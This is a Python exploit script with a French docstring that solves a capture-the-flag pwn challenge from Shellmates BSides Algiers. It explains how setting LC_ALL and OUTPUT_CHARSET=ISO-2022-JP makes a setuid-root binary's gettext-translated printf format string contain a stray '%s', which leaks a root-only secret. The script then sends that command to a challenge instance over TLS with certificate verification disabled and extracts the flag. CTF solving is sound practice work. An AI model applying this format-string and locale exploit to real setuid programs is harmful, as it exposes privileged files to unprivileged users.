#!/usr/bin/env python3
"""
NDayResearcher (pwn, id 75, type docker) — Shellmates BSides Algiers 2k26

La box expose un shell `researcher`. Le binaire /usr/local/bin/labtoken est
setuid root et prend son texte dans les catalogues gettext (fr/de/ja).
Le programme fait :
    printf(_("Lab token: %.8s******** (redacted)\n"), token);
Le paramètre de format vient donc de gettext, qui convertit le message traduit
vers le jeu de caractères désigné par OUTPUT_CHARSET.

Dans les exécutions setuid (AT_SECURE), glibc filtre LANG/LC_* mais — dans
cette version vulnérable — continue d'honorer OUTPUT_CHARSET.
On force la locale japonaise (catalogue ja_JP.UTF-8 installé), puis on demande
une conversion vers ISO-2022-JP. La chaîne traduite « トークン » se retrouve
encodée avec des octets JIS contenant 0x25 0x73 = "%s" :
    %H!<%/%s   (les caractères ト ー ク ン)
Résultat : printf interprète ce "%s" supplémentaire et affiche le premier
argument variadique, c'est-à-dire `token`, le contenu réel de /root/flag.txt
lu par le programme setuid root. Le vrai "%.8s" consomme ensuite une valeur
aberrante et affiche « (null) ».

Exploit :
    LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
"""
import socket, ssl, re, sys, time

# Hôte de l'instance Docker (varie selon l'instance lancée via POST /api/v1/container)
DEFAULT_HOST = "4hxih4wsoqdkg5ywhu6pq7-pwn-ndayresearcher.instances.bsides.shellmates.club"
DEFAULT_PORT = 443

COMMAND = "LC_ALL=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status\n"

def run(host, port):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((host, port), timeout=10)
    s = ctx.wrap_socket(raw, server_hostname=host)
    s.settimeout(3)

    def recv_until_prompt(timeout=4):
        data = b""
        end = time.time() + timeout
        while time.time() < end:
            try:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
                if b"$ " in data:
                    break
            except socket.timeout:
                break
        return data

    banner = recv_until_prompt()
    # attendre le prompt du shell
    for _ in range(10):
        if b"$ " in banner:
            break
        banner += recv_until_prompt(1)

    s.sendall(COMMAND.encode())
    out = recv_until_prompt(4)
    s.close()
    return out

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_PORT
    out = run(host, port)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}\r\n\x1b]+\}", out)
    if not m:
        print("[!] Flag introuvable dans la sortie", file=sys.stderr)
        sys.exit(1)
    print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
